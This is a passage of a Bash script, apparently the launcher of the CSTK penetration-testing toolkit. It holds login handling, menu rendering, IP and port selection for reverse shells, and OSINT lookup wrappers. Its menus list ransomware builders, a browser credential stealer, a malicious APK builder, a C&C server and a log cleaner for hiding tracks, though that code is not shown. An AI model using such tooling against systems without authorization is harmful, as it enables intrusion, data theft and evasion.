        echo -e "\n[ ⚠  ] User already exists.\n"
        sleep 2
        getpasswd "$name"
        return
    fi
    echo -n "[ 🔑 ] Enter new password: "
    read -r -s password
    while [[ -z "$password" ]]; do
        echo "Error: Password cannot be empty." >&2
        read -r -s password
    done
    echo
    echo -n "[ 🔁 ] Re-enter password to confirm: "
    read -r -s password2
    until [[ "$password" == "$password2" ]]; do
        echo "Passwords don't match"
        sleep 3
        read -rsp "Enter a password: " password
        echo "" # Prints a newline after the hidden input
        if [[ -z "$password" ]]; then
            echo "Error: Password cannot be empty." >&2
            exit 1
        fi
        read -rsp "Enter again to verify " password2
    done
    hashed_password=$(openssl passwd -6 -stdin <<< "$password")
    printf "%s\t\t%s\n" "$name" "$hashed_password" >>"$hash_file"
    echo -e "\n[ ✅ ] User '$name' added successfully!\n"
    getpasswd "$@"
}

getpasswd() {
    local name="$1"
    local attempts=0
    local max_attempts=3
    local cooldown=600 # 10 minutes
    local name ans stored_hash extracted_salt password passwd_offered
    if [[ -z "$name" ]]; then
        read -r -p "Enter Username: " name
    else
        name="$1"
    fi
    if ! grep -q "^${name}[[:space:]]" "$hash_file"; then
        echo -e "\n[ ⚠  ] Username not found. Register new user? (Y/n): "
        read -r ans
        ans=${ans,,}
        if [[ "$ans" =~ ^y$|^yes$|^$ ]]; then
            create_password "$@"
            return
        else
            exit 1
        fi
    fi
    stored_hash=$(grep "^${name}[[:space:]]" "$hash_file" | awk '{print $2}')
    extracted_salt=$(echo "$stored_hash" | cut -d'$' -f3)
    while true; do
        read -rsp "Enter your password: " password
        echo ""
        passwd_offered=$(printf "%s" "$password" | openssl passwd -6 -salt "$extracted_salt" -stdin)
        if [[ "$stored_hash" == "$passwd_offered" ]]; then
            maybe_show_first_run_tour
            main_menu
        fi
        ((attempts++))
        if (( attempts >= max_attempts )); then
            echo -e "\n[ 🔒 ] Too many failed attempts. Access denied."
            trap '' SIGINT SIGQUIT SIGILL SIGTERM SIGCONT SIGABRT SIGCHLD SIGHUP SIGTSTP SIGTTIN SIGTOU 2>/dev/null
            echo -e "[ ⏱  ] Locking out for $cooldown seconds..."
            sleep "$cooldown"
            attempts=0
        else
            echo "Incorrect Password. Try again."
            sleep 3
        fi
    done
}

strip_ansi() {
    local s
    printf -v s "%s" "$1"
    s="$(echo -ne "$s" | sed -r $'s/\x1B\\[[0-9;]*[mK]//g')"
    printf "%s" "$s"
}

visible_len() {
    local plain
    plain="$(strip_ansi "$1")"
    printf "%s" "${#plain}"
}

print_menu_line() {
    local idx="$1"
    local colored_title="$2" # e.g. "${g} Crypto Regex Search ${G}"
    local plain_title="$3"   # e.g. "Crypto Regex Search" (used for length calc)
    local desc="$4"
    local title_width="${5:-36}"
    local tlen
    tlen=$(visible_len "$plain_title")
    local pad=$((title_width - tlen))
    ((pad < 1)) && pad=1
    local cols
    cols=$(tput cols 2>/dev/null || echo 80)
    local reserved=8 # spaces for "X - " and some margin
    local desc_width=$((cols - title_width - reserved))
    ((desc_width < 20)) && desc_width=20
    printf "%2s - %s" "$idx" "$colored_title"
    printf '%*s' "$pad" ''
    echo "$desc" | fold -s -w "$desc_width" | {
        read -r firstline || firstline=""
        printf " %s\n" "$firstline"
        local subsequent_indent
        subsequent_indent=$((title_width + 6)) # spaces to align wrapped desc lines
        while read -r line; do
            printf "%*s%s\n" "$subsequent_indent" '' "$line"
        done
    }
}

print_menu() {
    local header="$1"
    shift
    local entries=("$@")
    echo
    echo -e "$header"
    echo
    local maxlen=0
    for e in "${entries[@]}"; do
        IFS='|' read -r idx colored plain desc <<<"$e"
        local len
        len=$(visible_len "$plain")
        ((len > maxlen)) && maxlen=$len
    done
    local title_width=$((maxlen + 2))
    ((title_width < 24)) && title_width=24
    ((title_width > 46)) && title_width=46
    for e in "${entries[@]}"; do
        IFS='|' read -r idx colored plain desc <<<"$e"
        print_menu_line "$idx" "$colored" "$plain" "$desc" "$title_width"
    done
    echo
}

main_menu() {
    check_hash || exit 1
    load_fonts_config
    load_auto_update_status
    show_header_if_enabled || true
    clear
    if [[ "$columns" -gt 130 ]]; then
        logo_main2
    else
        logo_main
    fi
    printf '%b\n' "${O}TOOLS:${g}" \
        " 1 -${B} OSINT${g}" \
        " 2 -${B} PAYLOADS${g}" \
        " 3 -${B} POST EXPLOIT${g}" \
        " 4 -${B} ETC${g}" \
        " 5 -${B} DEFENSE${g}" \
        " 6 -${B} Private Loot / Malware / Logs and Backups${g}" \
        "${O}ENGAGEMENTS:${g}" \
        " G -${B} Optional Engagements / Scope / Guarded Operations${g}" \
        " L -${B} Explicit Standalone Lab Mode${g}" \
        "${O}AUTOMATION / UPDATES:${g}" \
        " U -${B} Check / Install CSTK Updates${g}" \
        " A -${B} Toggle Automatic Updates ${Y}(Currently: $AUTO_UPDATES_ENABLED)${g}" \
        " B -${B} Toggle Authentication ${Y}(Currently: $AUTH_ENABLED)${g}" \
        " C -${B} Toggle Animated Headers ${Y}(Currently: $FONTS_ENABLED)${g}" \
        "${O}HELPERS:${g}" \
        " T -${B} TTY Shell Upgrade Guide${g}" \
        " M -${B} Man Page${g}" \
        " H -${B} Help Files${g}" \
        " X -${R} Exit${X}"

    read -r -p "${O} ${AA} ${X}" num || return 0
    case "$num" in
        [1-4]) handle_input "$num" ;;
        [Gg]) clear; engagement_manager_menu; main_menu ;;
        [Ll]) select_standalone_lab; main_menu ;;
        5|8) clear; defense_menu; main_menu ;;
        6|7) clear; private_data_menu; main_menu ;;
        [Uu]) clear; run_update_manager update; wait_and_return ;;
        [Aa]) clear; set_auto_updates toggle; sleep 2; main_menu ;;
        [Bb]) toggle_auth && sleep 3 && main_menu ;;
        [Cc]) toggle_fonts && sleep 3 && main_menu ;;
        [Tt]) clear; show_tty_upgrade_guide; wait_and_return ;;
        [Mm]) clear; show_man_page; wait_and_return ;;
        [Hh]) clear; more_help; wait_and_return ;;
        [Xx]) exit 0 ;;
        *) main_menu ;;
    esac
}

handle_input() {
    case "$1" in
        1)  clear; logo_osint ; a="$AO" ; header="${O} \n\n Enter OSINT Tool Number:${g}"
            entries=(
                "1|${G} ip address lookup${B}|ip address lookup| GPS Coordinates, city, state, ISP  ${g}"
                "2|${G} ping sweeper tool${B}|ping sweeper tool| Automate a ping sweep of ip XXX.XXX.XXX.1-256 ${g}"
                "3|${G} nmap tool${B}|nmap tool| Automated nmap helper script ${g}"
                "4|${G} auto enum${B}|auto enum| Automated nslookup, dig, sublist3r, mysql, nikto, gobuster, wpscan and more ${g}"
                "5|${G} pawned email check${B}|pawned email check| Check __@domain.com breached email/password combos or a single email ${g}"
                "6|${G} google dorks helper${B}|google dorks helper| Search terms for passwords, exploits, vulnerabilities 7000 options ${g}"
                "7|${G} email search tool${B}|email search tool| Search for a email linked to 100+ social media accounts ${g}"
                "8|${G} password attack tool${B}|password attack tool| Crack online/offline passwords using a number of different tools ${g}"
                "9|${G} auto vuln search${B}|auto vuln search| Search for vulnerabilities on an IP range using nrich and searchsploit ${g}"
                "A|${G} user name generator${B}|user name generator| Takes 3 username variables and 3 extensions ${g}"
                "B|${G} ssh enum remote target${B}|ssh enum remote target| Enumerate a linux target on ssh needs username and password ${g}"
                "C|${G} waf detect${B}|waf detect| Detect a firewall on a single website or multiple websites from a file ${g}"
                "X|${R} Back to main menu${X}|Back to main menu|${X}"
            )
            print_menu "$header" "${entries[@]}"
            ;;
        2)  clear; logo_payload ; a="$AP" ; header="${O} \n\n Enter Payload Tool Number:${g}"
            entries=(
                "1|${G} Encrypted netcat shell${B}|Encrypted netcat shell| Create a nc binding/reverse script ${g}"
                "2|${G} Back door creation tool${B}|Back door creation tool| Linux reverse shell script that test over 30 exploits ${g}"
                "3|${G} Ransomware scripts${B}|Ransomware scripts| Create a Ransomware encryption/decryption shell scripts ${g}"
                "4|${G} Multi OS reverse shells${B}|Multi OS reverse shells| Many Payload types using encoding and tricky distribution methods ${g}"
                "5|${G} No touch disk payload${B}|No touch disk payload| Create a payload that runs in memory once transferred to a website  ${g}"
                "6|${G} Start a DoS Bomb${B}|Start a DoS Bomb| Create a zip bomb, computer-killer payload, or fork bomb ${g}"
                "7|${G} SSH Payload script${B}|SSH Payload script| Replaces users .ssh directory adding your private key and restricting access ${g}"
                "8|${G} Metasploit (msfvenom)${B}|Metasploit (msfvenom)| Create a script or embed a binary file for remote connection ${g}"
                "9|${G} APK Builder${B}|APK Builder| Create a malicious Android .apk for remote access ${g}"
                "A|${G} Command and Control Server${B}|Command and Control Server| A C&C Server for remote access connections and payloads ${g}"
                "X|${R} Back to main menu ${X}|Back to main menu${X}"
            )
            print_menu "$header" "${entries[@]}"
            ;;
        3)  clear; logo_postexploit ; a="$AX" ; header="${O} \n\n Enter Exploit Tool Number:${g}"
            entries=(
                "1|${G} Check if on VM${B}|Check if on VM| Did i gain a shell on a Virtual Machine ${g}"
                "2|${G} Web browser info stealer${B}|Web browser info stealer| Gather passwords, cookies, user history, and more Firefox, Chrome, others ${g}"
                "3|${G} Crypto Regex Search${B}|Crypto Regex Search| Find Crypto wallets or credit cards numbers on a system ${g}"
                "4|${G} File Permissions Exploitation${B}|File Permissions Exploitation| Sudo, Root Permissions Exploit ${g}"
                "5|${G} Check Kernel Exploits${B}|Check Kernel Exploits| Checks for kernel exploits on the current computer ${g}"
                "6|${G} Embed a command on start up${B}|Embed a command on start up| Embed a command that runs on system start ${g}"
                "7|${G} Brute Force a locked file${B}|Brute Force a locked file| Brute force a zip, rar, 7z password protected file using a password list ${g}"
                "8|${G} Files of Interest${B}|Files of Interest| Find Interesting files on Linux systems ${g}"
                "9|${G} In-Memory Password Audit${B}|In-Memory Password Audit| Best-effort check of supported live processes for recoverable passwords ${g}"
                "X|${R} Back to main menu${X}|Back to main menu${X}"
            )
            print_menu "$header" "${entries[@]}"
            ;;
        4)  clear; logo_etc ; a="$AE" ; header="${O} \n\n Enter Tool Number:${g}"
            entries=(
                "1|${G} Users and Shells${B}|Users and Shells| Find all users and their default shells local computer ${g}"
                "2|${G} Python Web server${B}|Python Web server| Start a webserver for File Transfers ${g}"
                "3|${G} Extract Archive files${B}|Extract Archive files| Opens a tar, 7z, zip, dpkg, plus many more archives - non password protected ${g}"
                "4|${G} Openssl Helper${B}|Openssl Helper| Public/Private keys, hashing, checksums, encrypt/decrypt, random byte generator ${g}"
                "5|${G} Secret Message${B}|Secret Message| Create or decode a secret message hidden in a gpg key  ${g}"
                "6|${G} Create Binary${B}|Create Binary| Takes a bash/sh shell script and creates a non readable executable binary file ${g}"
                "7|${G} Portable assessment kit${B}|Portable assessment kit| Export the standalone Zip2Go local assessment archive ${g}"
                "8|${G} Array Encryption Script${B}|Array Encryption Script| Create a complex array executable script of users chosen command ${g}"
                "9|${G} Log Cleaning Tool${B}|Log Cleaning Tool| Run a program to clean users logs for hiding tracks ${g}"
                "A|${G} Arsenal-ng${B}|Arsenal-ng| Use the current systems available tools to your advantage with syntax help ${g}"
                "B|${G} Hash Identify${B}|Hash Identify| Attempts to identify the hash(s) of a users STDIN or a file ${g}"
                "C|${G} CSTK AI Analyst${B}|CSTK AI Analyst| Defensive analysis through an operator-selected AI endpoint ${g}"
                "X|${R} Back to main menu ${X}|Back to main menu${X}"
            )
            print_menu "$header" "${entries[@]}"
            ;;
        *)  main_menu ;;
    esac
    read -r -p "${O} ${a} ${X}" choice || return 0
    execute_tool "$1" "$choice"
}

execute_tool() {
    case $1 in
        1) case $2 in
            1) find_that_ip ;;
            2) sweep_ip ;;
            3) nmap_tool ;;
            4) enum_tool ;;
            5) breach_parse_wrapper ;;
            6) google_dorks ;;
            7) email_search ;;
            8) pass_attack ;;
            9) vuln_searcher ;;
            A|a) username_gen ;;
            B|b) ssh_enum ;;
            C|c) waf_detect ;;
            X|x) main_menu ;;
            *) main_menu ;;
           esac
           ;;
        2) case $2 in
            1) netcat_choice ;;
            2) rev_shells ;;
            3) ransomware_shell_options ;;
            4) rev_shells_all ;;
            5) no_touch_script ;;
            6) dos_bomb_attack ;;
            7) ssh_attack ;;
            8) msf_payloads ;;
            9) apk_killer ;;
            A|a) cnc_server ;;
            X|x) main_menu ;;
            *) main_menu ;;
           esac
           ;;
        3) case $2 in
            1) check_the_vm ;;
            2) browser_data_wrapper ;;
            3) crypto_catch ;;
            4) check_gtfob ;;
            5) linux_exploits_check ;;
            6) startup_command ;;
            7) brute_force_file ;;
            8) files_of_interest ;;
            9) inmem_password_stealer ;;
            X|x) main_menu ;;
            *) main_menu ;;
           esac
           ;;
        4) case $2 in
            1) users_and_shells ;;
            2) py_web_server ;;
            3) extract_arch ;;
            4) r_b_g_wrapper ;;
            5) gpg_lookalike_wrapper ;;
            6) create_exe_binary ;;
            7) post_x_2_go ;;
            8) array_enc_script ;;
            9) log_cleaning_tool ;;
            A|a) arsenal ;;
            B|b) hash_id ;;
            C|c) cstk_ai_analyst ;;
            X|x) main_menu ;;
            *) main_menu ;;
           esac
           ;;
        *) main_menu ;;
    esac
}

error_font() {
    logo_error
    echo -e "${R} \nBad Option: Returning to Main Menu \n ${X} "
    wait_and_return
}
# Grab  user IP to use for reverse shells Etc...
getip() {
    valid_ipv4() {
        local ip IFS
        ip=$1
        IFS=.
        local -a a
        read -r -a a <<<"$ip"
        [[ ${#a[@]} -eq 4 ]] || return 1
        for oct in "${a[@]}"; do
            [[ "$oct" =~ ^[0-9]+$ ]] || return 1
            ((oct >= 0 && oct <= 255)) || return 1
        done
        return 0
    }

    find_your_ip() {
        local default_port ans ip_ext tmp ip_list i choice port
        default_port=${1:-4444}
        A=${A:-"Choose IP ==>"}
        if [[ -n "${GETIP_NONINTERACTIVE:-}" ]]; then
            local ni=${GETIP_NONINTERACTIVE}
            if [[ "$ni" == *:* ]]; then
                chosen_ip="${ni%%:*}"
                chosen_port="${ni##*:}"
            else
                chosen_ip="$ni"
                chosen_port="$default_port"
            fi
            if ! valid_ipv4 "$chosen_ip"; then
                echo -e "${R}GETIP_NONINTERACTIVE invalid IPv4: $chosen_ip${X}"
                return 1
            fi
            if ! [[ "$chosen_port" =~ ^[0-9]+$ ]] || ((chosen_port < 1 || chosen_port > 65535)); then
                echo -e "${R}GETIP_NONINTERACTIVE invalid port: $chosen_port${X}"
                return 1
            fi
            export chosen_ip chosen_port
            return 0
        fi
        ip_ext="$(timeout --foreground 5s dig -4 @resolver1.opendns.com ANY myip.opendns.com +short 2>/dev/null || true)"
        [[ -z "$ip_ext" ]] && ip_ext="$(curl -4fsS --connect-timeout 3 --max-time 5 https://diagnostic.opendns.com/myip 2>/dev/null || true)"
        [[ -z "$ip_ext" ]] && ip_ext="$(curl -4fsS --connect-timeout 3 --max-time 5 https://ifconfig.co 2>/dev/null || true)"
        mapfile -t ip_list < <(ip -4 addr show scope global 2>/dev/null | awk '/inet /{print $2}' | cut -d/ -f1 || true)
        echo -e "${g}\nAvailable IP addresses:${X}"
        i=1
        declare -a _opts
        if [[ -n "$ip_ext" ]]; then
            printf "  %2d) External: %s\n" "$i" "$ip_ext"
            _opts[i]="$ip_ext"
            ((i++))
        fi
        for tmp in "${ip_list[@]}"; do
            printf "  %2d) Local:    %s\n" "$i" "$tmp"
            _opts[i]="$tmp"
            ((i++))
        done
        printf "  %2d) Other (enter manually)\n\n" "$i"
        _opts[i]="OTHER"
        while true; do
            read -r -p "${g} Select option number: ${AA} ${X} " choice
            if ! [[ "$choice" =~ ^[0-9]+$ ]]; then
                echo -e "${R}Invalid number. Try again.${X}" && continue
            fi
            if ((choice >= 1 && choice < i)); then
                chosen_ip="${_opts[$choice]}"
            elif ((choice == i)); then
                read -r -p "${P} Enter IP manually: ${AA} ${X} " chosen_ip
            else
                echo -e "${R}Choice out of range. Try again.${X}" && continue
            fi

            if valid_ipv4 "$chosen_ip"; then
                break
            else
                echo -e "${R}Invalid IPv4 format. Try again.${X}"
            fi
        done
        while true; do
            read -r -p "Enter port (1-65535) [${default_port}]: CSTK ==>  " port
            port="${port:-$default_port}"
            if [[ "$port" =~ ^[0-9]+$ ]] && ((port >= 1 && port <= 65535)); then
                chosen_port="$port"
                break
            fi
            echo -e "${R}Invalid port. Try again.${X}"
        done
        while true; do
            echo -e "\n${g}You selected: ${G}${chosen_ip}:${chosen_port}${X}\n"
            read -r -p "${Y} Is this correct? (Y/N): ${AA} ${X} " ans
            case "$ans" in
            [Yy]*) break ;;
            [Nn]*)
                echo -e "${Y}Restarting selection...${X}"
                getip "$default_port"
                return
                ;;
            *) echo -e "${R} Please answer with a Y or N.${X}" ;;
            esac
        done
        export chosen_ip chosen_port
        return 0
    }
    if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
        find_your_ip "${1:-}"
        echo -e "\nChosen IP: ${G}${chosen_ip}${X}  Port: ${G}${chosen_port}${X}"
    fi
}

# ##### OSINT FUNCTIONS #####
# Class:OSINT - Tool:IP Lookup - Option 1 (Automated Script Run)
# Scripts needing a ip address and or port number will call this function for help
find_that_ip() {
    engagement_dispatch_guard find_that_ip || { wait_and_return; return 1; }
    local data data2 status ports vuln city regionName country zip lat lon isp ip_results
    clear
    osint_findip_frame
    sleep 5
    echo -e "${G} \nProvide an IP address to look up:\n ${X}"
    read -r -p "CSTK ==>  " IP
    if ! data=$(curl -qfsS --connect-timeout 5 --max-time 10 --globoff \
            "http://ip-api.com/json/$IP" 2>/dev/null); then
        data='{"status":"fail"}'
        echo -e "${Y}IP geolocation timed out or was unavailable after 10 seconds; continuing with any other available result.${X}"
    fi
    if ! data2=$(curl -qfsS --connect-timeout 5 --max-time 10 --globoff \
            "https://internetdb.shodan.io/$IP" 2>/dev/null); then
        data2='{"ports":[],"vulns":[]}'
        echo -e "${Y}InternetDB timed out or was unavailable after 10 seconds; continuing.${X}"
    fi
    status=$(echo "$data" | jq -r '.status')
    ports=$(echo "$data2" | jq -r '.ports' | tr -d '[]' | tr -d "[:space:]")
    vuln=$(echo "$data2" | jq -r '.vulns' | tr -d '[]' | tr -d "[:space:]")
    if [[ $status == "success" ]]; then
        clear
        city=$(echo "$data" | jq -r '.city')
        regionName=$(echo "$data" | jq -r '.regionName')
        country=$(echo "$data" | jq -r '.country')
        zip=$(echo "$data" | jq -r '.zip')
        lat=$(echo "$data" | jq -r '.lat')
        lon=$(echo "$data" | jq -r '.lon')
        isp=$(echo "$data" | jq -r '.isp')
        echo -e "\n\nUser: \t $user \nDate: \t $DATE \nSearched IP: \t $IP \n--------------------------------------------------------- \nCity: \t $city \nState: \t $regionName \nCountry: \t $country \nZip: \t $zip \nLatitude: \t $lat \nLongitude: \t $lon \nInternet Service Provider: \t  $isp \nOpen Ports: \t $ports \nPossible Vulnerabilities: \t $vuln" | tee -a "$Loot/IP-Lookup.txt"
        echo -e "${G}\nInformation saved in $Loot/IP-Lookup.txt ${X}"
        ip_results=1
    else
        echo -e "${R} Failed to retrieve information. ${X}"
        echo -e "\n\nUser: \t $user \nDate: \t $DATE \nSearched IP: \t $IP \nResults: \t Failed to retrieve information." >>"$Loot/IP-Lookup.txt"
        ip_results=0
    fi
    if runtime_logging_enabled; then
        echo -e "User:\t$user\nDate:\t$DATE\nip address:\t$IP" >> "$log/IP-Lookup.log"
        if [[ "$ip_results" == 1 ]]; then
            echo -e "Results from scan:\tFound" >> "$log/IP-Lookup.log"
        else
            echo -e "Results from scan:\tNOT FOUND" >> "$log/IP-Lookup.log"
        fi
        echo -e "---\n\n" >> "$log/IP-Lookup.log"
    fi
    wait_and_return
}

# Class:OSINT - Tool:Ping Sweeper - Option 2 (Wrapper used)
sweep_ip() {
    engagement_dispatch_guard sweep_ip || { wait_and_return; return 1; }
	local file
	file="$bin/Osint_sweeper"
    clear
    osint_ipsweep_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    if runtime_logging_enabled; then
        printf "User Name:\t$USER\nDate and Time:\t$DATE\nScript Ran:\tPing-Sweeper\n\n" >>"$log/ping_sweeper.log"
    fi
    wait_and_return
}

# Class:OSINT - Tool:Nmap helper script - Option 3  (Wrapper used)
nmap_tool() {
    engagement_dispatch_guard nmap_tool || { wait_and_return; return 1; }
	local file
	file="$bin/Osint_IP_Sweeper_Wizard"
    clear
    osint_nmap_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    clear
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class:OSINT - Tool:Automated Enumeration Script - Option 4 (Wrapper used)
enum_tool() {
    engagement_dispatch_guard enum_tool || { wait_and_return; return 1; }
	local enum_bin enum_rc enum_started=$SECONDS enum_status
	enum_bin="$bin/Osint_enum"
    clear
    osint_enum_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    echo -e "\nEnter Website URL: \nExample hackersunit.com \n"
    read -r -p "CSTK ==>  " dom
    timeout --foreground --signal=TERM --kill-after=10s 2h \
        "$cstk_wrapper" "$enum_bin" "$dom" -a
    enum_rc=$?
    if [[ $enum_rc -eq 124 || $enum_rc -eq 137 ]]; then
        echo -e "${Y}Automated enumeration reached its 2-hour safety limit. Partial results were kept where supported.${X}"
        enum_status="Timed out (partial results may exist)"
    elif [[ $enum_rc -ne 0 ]]; then
        echo -e "${Y}Automated enumeration ended with status $enum_rc; returning to CSTK.${X}"
        enum_status="Failed (exit $enum_rc)"
    else
        enum_status="Completed"
    fi
    print_execution_summary 'Automated Enumeration' "$enum_status" "$((SECONDS - enum_started))" "$Loot"
    if runtime_logging_enabled; then
        echo -e "User Name:\t$USER\nDate and Time:\t$DATE\nScript Ran:\tAutomated Enumeration Script\n\n" >>"$log/auto_enum_script.log"
    fi
    wait_and_return
}

# Class:OSINT - Tool:Email Parser - Option 5 (Wrapper used)
breach_parse_wrapper() {
    engagement_dispatch_guard breach_parse_wrapper || { wait_and_return; return 1; }
    local breach_parse_bin breach_parse_single_bin data
	breach_parse_bin="$bin/Osint_breach_parse"
	breach_parse_single_bin="$bin/Osint_breach_parse_single"
	data="$home_dir/data"
    clear
    if ! [ -d "$data" ]; then
        echo -e "${R}   [WARNING] Files are not available. ${X} \n"
        echo -e "${G}   [INFO] To download the needed files rerun the install.sh script. ${X} \n"
        echo -e "${g}   [IMPORTANT] You need a minimum of 45 Gb Free disk space or install.sh script will not install. ${X}"
        wait_and_return
    fi
    osint_breached_frame
    sleep 5
    echo -e "${G} \nAre you searching for: ${R} \n1 -${P} single breached email account ${R} \n2 -${P} full breached domain email accounts ${R} \n3 -${P} main menu ${X}"
    read -r -n 1 -p "CSTK ==>  " opt
    if [[ "$opt" == 1 ]]; then
        echo -e "${G} \nEnter the email address to search ${X}"
        read -r -p "CSTK ==>  " email
        export CSTK_MAIN_RUNNER=1
        "$cstk_wrapper" "$breach_parse_single_bin" "$email"
    elif [[ "$opt" == 2 ]]; then
        export CSTK_MAIN_RUNNER=1
        "$cstk_wrapper" "$breach_parse_bin"
    else
        main_menu
    fi
    wait_and_return
}

# Class:OSINT - Tool:Google Dorks - Option 6
google_dorks() {
    engagement_dispatch_guard google_dorks || { wait_and_return; return 1; }
    clear
    osint_googledorks_frame
    sleep 5
    local BASIC_FILE SPECIAL_FILE FULL_FILE ADVANCED_FILE FILE SELECTED_DORK
    BASIC_FILE="$lib/GD_Basic.txt"
    SPECIAL_FILE="$lib/GD_Special.txt"
    FULL_FILE="$lib/GD_Full_List.txt"
    ADVANCED_FILE="$lib/GD_Advanced.txt"
    while true; do
        CATEGORY=$(echo -e "\nBasic\nSpecial\nFull\nAdvanced\nBack" | fzf --prompt="Select dork category (Basic: dork patterns) (Special: start with special character) (Advanced: Advanced google dorks) (Full: Full List 7000+) (or Back to exit): ")
        case $CATEGORY in
        Basic)
            FILE=$BASIC_FILE
            ;;
        Special)
            FILE=$SPECIAL_FILE
            ;;
        Full)
            FILE=$FULL_FILE
            ;;
        Advanced)
            FILE=$ADVANCED_FILE
            ;;
        Back | "")
            echo -e "${R} \nExiting or no selection made. Exiting. ${X}"
            wait_and_return
            ;;
        *)
            echo -e "${R} \nInvalid selection. Please try again. ${X}"
            continue
            ;;
        esac
        if [[ ! -f $FILE ]]; then
            echo -e "${R} \nFile $FILE not found. Exiting. ${X}"
            exit 3
        fi
        echo -e "${P} \nSearching within ${X} $CATEGORY ${P} dorks... ${X}"
        SELECTED_DORK=$(fzf --prompt="Search $CATEGORY dorks (or press Esc to go back): " <"$FILE")
        if [[ -z $SELECTED_DORK ]]; then
            echo -e "${R} \nNo dork selected, returning to category selection... ${X}"
            continue
        fi
        echo -e "${G} \nSelected dork: ${X} $SELECTED_DORK"
        break
    done
    wait_and_return
}

# Class:OSINT - Tool: holehe email finder - Program 7
email_search() {
    engagement_dispatch_guard email_search || { wait_and_return; return 1; }
    local holehe_rc=0 holehe_started=$SECONDS holehe_status
    clear
    osint_socialemail_frame
    sleep 5
    echo -e "${G} \nEnter email address to search the web for. \n ${X}"
    read -r -p "Social Media Email Search -> " email
    echo -e "${O} \nWould you like in CSV format? Y/N \n ${X}"
    read -r -p "Social Media Email Search -> " cho
    if [[ "$cho" =~ [Yy] ]]; then
        timeout --foreground --signal=TERM --kill-after=5s 10m \
            holehe --only-used --csv "$email" | grep '[+]'
        holehe_rc=${PIPESTATUS[0]}
    elif [[ "$cho" =~ [Nn] ]]; then
        timeout --foreground --signal=TERM --kill-after=5s 10m \
            holehe --only-used "$email" | grep '[+]'
        holehe_rc=${PIPESTATUS[0]}
    else
        echo -e "${R} \nBad option ${X}"
        error_font
        holehe_rc=0
        holehe_status="Cancelled (invalid menu choice)"
    fi
    if [[ -n "$holehe_status" ]]; then
        :
    elif [[ ${holehe_rc:-0} -eq 124 || ${holehe_rc:-0} -eq 137 ]]; then
        echo -e "${Y}Email search reached its 10-minute safety limit; returning to CSTK.${X}"
        holehe_status="Timed out"
    elif [[ ${holehe_rc:-0} -ne 0 ]]; then
        holehe_status="Completed with no matching output or tool error (exit $holehe_rc)"
    else
        holehe_status="Completed"
    fi
    print_execution_summary 'Social Email Search' "$holehe_status" "$((SECONDS - holehe_started))" 'Terminal output'
    wait_and_return
}

# Class:OSINT - Tool: password attack - Program 8 (Wrapper Used)
pass_attack() {
    engagement_dispatch_guard pass_attack || { wait_and_return; return 1; }
	local file
	file="$bin/Osint_password_attack"
    clear
    osint_passattack_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class:OSINT - Tool: Automated Vulnerability Search tool - Program 9 (Wrapper Used)
vuln_searcher() {
    engagement_dispatch_guard vuln_searcher || { wait_and_return; return 1; }
	local file
	file="$bin/Osint_auto_vuln_finder"
    clear
    osint_vulnfind_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# Class:OSINT - Tool: Username Generator - Program A
username_gen() {
    engagement_dispatch_guard username_gen || { wait_and_return; return 1; }
    local name1 name2 name3 role1 role2 role3
    clear
    osint_username_gen_frame
    sleep 5
    echo -e "Enter up to 3 username(s) to test \n\tExample: jon john johnny separated by a space without quotes"
    read -r name1 name2 name3
    echo -e "Enter up to 3 additions to adjust into username \n\tExample: lastname admin III separated by a space without quotes"
    read -r role1 role2 role3
    if run_as_cstk_user python3 - "$Loot" "$name1" "$name2" "$name3" "$role1" "$role2" "$role3" <<'PY'
import itertools
import sys
import tempfile

values = sys.argv[2:]
if any(value and (len(value) > 64 or any(ord(char) < 32 or ord(char) == 127 for char in value)) for value in values):
    print('Use up to 64 characters per name and omit control characters.', file=sys.stderr)
    raise SystemExit(2)
def variants(word):
    return [word, word.capitalize(), word.upper()]
with tempfile.NamedTemporaryFile(mode='w', encoding='utf-8', prefix='usernames-', suffix='.txt', dir=sys.argv[1], delete=False) as output:
    for name, role, separator in itertools.product(values[:3], values[3:], ('', '_', '-')):
        for first, second in itertools.product(variants(name), variants(role)):
            line = first + separator + second
            if any(char.isalnum() for char in line):
                output.write(line + '\n')
    print('Username list saved: ' + output.name)
PY
    then
        wait_and_return
    else
        echo "Username generator could not create the list."
        wait_and_return
    fi
}

# Class:OSINT - Tool: SSH Enumeration - Program B (Wrapper Used)
ssh_enum() {
    engagement_dispatch_guard ssh_enum || { wait_and_return; return 1; }
    local file ssh_enum_rc=0 ssh_enum_started=$SECONDS ssh_enum_status
	file="$bin/Osint_ssh_enum_remote_host"
    clear
    osint_ssh_enum_frame
    sleep 5
    echo -e "${G}Enter the username.${B} \nExample jon, matt, tom. ${X}"
    read -r name
    echo -e "${g}Enter the ip address of ${R} $name. ${X} "
    read -r address
    echo -e "${P} $name@$address \n${G} Correct Y/n"
    read -r ans
    if [[ "$ans" =~ [Nn] ]]; then
        ssh_enum
    else
        export CSTK_MAIN_RUNNER=1
        timeout --foreground --signal=TERM --kill-after=10s 30m \
            "$cstk_wrapper" "$file" "$name@$address"
        ssh_enum_rc=$?
        if [[ $ssh_enum_rc -eq 124 || $ssh_enum_rc -eq 137 ]]; then
            echo -e "${Y}SSH enumeration reached its 30-minute safety limit; returning to CSTK.${X}"
            ssh_enum_status="Timed out"
        elif [[ $ssh_enum_rc -ne 0 ]]; then
            ssh_enum_status="Failed (exit $ssh_enum_rc)"
        else
            ssh_enum_status="Completed"
        fi
        print_execution_summary 'SSH Enumeration' "$ssh_enum_status" "$((SECONDS - ssh_enum_started))" "$Loot"
    fi
    wait_and_return
}

# Class:OSINT - Tool Waf Detect - Program C (Wrapper Used)
waf_detect() {
    engagement_dispatch_guard waf_detect || { wait_and_return; return 1; }
    local file
    file="$bin/Osint_waf_detect_bounded"
    clear
    osint_waf_detect_frame
    sleep 5
    export CSTK_MAIN_RUNNER=1
    "$cstk_wrapper" "$file"
    wait_and_return
}

# ##### PAYLOADS FUNCTIONS #####
# Class:PAYLOADS - Tool: Netcat Bind/Reverse Shells - Option 1
netcat_choice() {
    engagement_dispatch_guard netcat_choice || { wait_and_return; return 1; }
    clear
